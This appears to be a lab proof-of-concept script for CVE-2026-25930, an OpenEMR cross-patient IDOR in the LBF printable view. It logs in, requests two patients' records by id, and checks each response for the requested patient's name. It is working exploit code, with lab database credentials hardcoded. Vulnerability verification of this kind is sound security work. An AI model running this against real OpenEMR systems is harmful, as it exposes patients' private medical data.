#!/usr/bin/env python3
"""
CVE-2026-25930 - OpenEMR < 8.0.0 LBF printable view cross-patient IDOR (read/confirm only)

interface/forms/LBF/printable.php takes `patientid` (and formid/visitid) straight from the
request and renders that patient's name, DOB and LBF form data with NO check that the form/
patient belongs to the session's active patient or that the caller is authorized for it (the
8.0.0 fix adds a formOwner pid/encounter verification + an "Unauthorized attempt" audit log).
Any authenticated user can therefore read an arbitrary patient's record by id (CWE-639).

Read/confirm only, cross-patient: with two patients seeded (1001, 1002), request the printable
view for EACH patientid in turn and show the response discloses the REQUESTED patient's
demographics - i.e. the output is driven by the request param, not the session/ownership. No
data is modified.

Routed to 8087 (7.0.4.0, < 8.0.0; openemr-7040src). The former 7.0.4.0 lab on 8081
(openemr-lab-704) no longer exists. The DB container is chosen from the target port. If the
caller passes --target http://127.0.0.1:8081 explicitly (e.g. the INSTALLED map in
src/batch_2026.py), that routing must be updated to 8087 as well.

Login: data/cve_2026_25930.json declares identity "clinician", while this PoC defaulted to
"lowpriv", an account that the clean-env reset (stage0.reset_clean) deletes. The default is now
clinician, and clinician is also tried if another requested account cannot log in.

NOT VERIFIED: this correction has not been run against the lab, and the live account state was
not inspected, so the missing lowpriv account is the likely cause rather than a proven one. The
same login error also appears if AMENDER_PASSWORD is unset or differs from the password used
for Stage 0, which no change to this file can fix.

Stage 0 must also seed patient 1002 (stage0_patients.ensure_two_patients). stage0.ensure_seed
creates only 1001, with last name "Patient", which can match ordinary page text; a warning is
printed in that case because the 1001 match is then weak evidence.
Two-phase session login.
"""
import argparse, os, sys
from urllib.parse import urlparse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _amender_lib import session_login, get_csrf

EP = "/interface/forms/LBF/printable.php"

# Identity declared for this CVE in data/cve_2026_25930.json (provisioned by Stage 0).
CONFIG_USER = "clinician"

# Target port -> lab DB container (see logs/lab_targets.json); affected builds only.
DB_CONTAINERS = {
    8081: "openemr-lab-704-mysql-1",
    8087: "openemr-7040src-mysql",
    8088: "openemr-7034src-mysql",
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8087")
    ap.add_argument("--user", default=CONFIG_USER)
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    ap.add_argument("--victim", default="1001")
    ap.add_argument("--other", default="1002")
    a, _ = ap.parse_known_args()
    a.target = a.target.rstrip("/")
    db_container = DB_CONTAINERS.get(urlparse(a.target).port)
    if db_container is None:
        print(f"[-] no lab DB container known for target {a.target}"); return 2

    # Requested account first, then the identity this CVE's config provisions.
    users = list(dict.fromkeys([a.user, CONFIG_USER]))
    sess = None
    for user in users:
        sess = session_login(a.target, a.site, user, a.password)
        if sess is not None:
            print(f"[*] logged in to {a.target} as {user}")
            break
    if sess is None:
        print(f"[-] login failed (or target unreachable): {a.target} as {'/'.join(users)}; "
              "check that AMENDER_PASSWORD matches the Stage 0 password"); return 2
    tok = get_csrf(sess, a.target, a.site)

    import subprocess, tempfile, os as _os
    def fetch_text(pidv):
        r = sess.get(a.target + EP, params={"site": a.site, "patientid": pidv,
                     "formname": "LBF", "csrf_token_form": tok}, timeout=30, verify=False)
        if r.headers.get("content-type", "").startswith("application/pdf"):
            fd, pth = tempfile.mkstemp(suffix=".pdf"); _os.write(fd, r.content); _os.close(fd)
            txt = subprocess.run(["pdftotext", pth, "-"], capture_output=True, text=True, timeout=30).stdout
            _os.unlink(pth)
            return r.status_code, txt
        return r.status_code, r.text

    def lname(pidv):
        r = subprocess.run(["docker", "exec", "-i", db_container, "sh", "-lc",
              f"mysql -uroot -proot openemr -N -e \"SELECT lname FROM patient_data WHERE pid={int(pidv)}\""],
              capture_output=True, text=True, timeout=30)
        if r.returncode != 0:
            print(f"[-] DB lookup failed in {db_container}: {r.stderr.strip()[:200]}")
        return r.stdout.strip()

    lv, lo = lname(a.victim), lname(a.other)
    if not lv or not lo:
        print(f"[-] patients {a.victim}/{a.other} not found in {db_container}; "
              "Stage 0 must seed both with distinct last names"); return 2
    for pidv, name in ((a.victim, lv), (a.other, lo)):
        if name.lower() == "patient":
            print(f"[!] last name '{name}' of patient {pidv} is also ordinary page text; "
                  "its match below is weak evidence")
    sv, bv = fetch_text(a.victim)
    so, bo = fetch_text(a.other)
    disc_v = bool(lv) and lv in bv
    disc_o = bool(lo) and lo in bo
    print(f"[proof] GET printable.php?patientid={a.victim} -> http {sv}, discloses '{lv}'={disc_v}")
    print(f"[proof] GET printable.php?patientid={a.other} -> http {so}, discloses '{lo}'={disc_o}")
    if disc_v and disc_o and lv != lo:
        print("[+] CVE-2026-25930 CONFIRMED - printable.php renders whichever patient's record "
              "the request names (patientid is attacker-controlled, no ownership/session binding). "
              "Cross-patient disclosure. NOTE: OpenEMR core has no per-patient ACL, so practical "
              "impact depends on deployment; the missing binding is the defect the 8.0.0 fix adds.")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
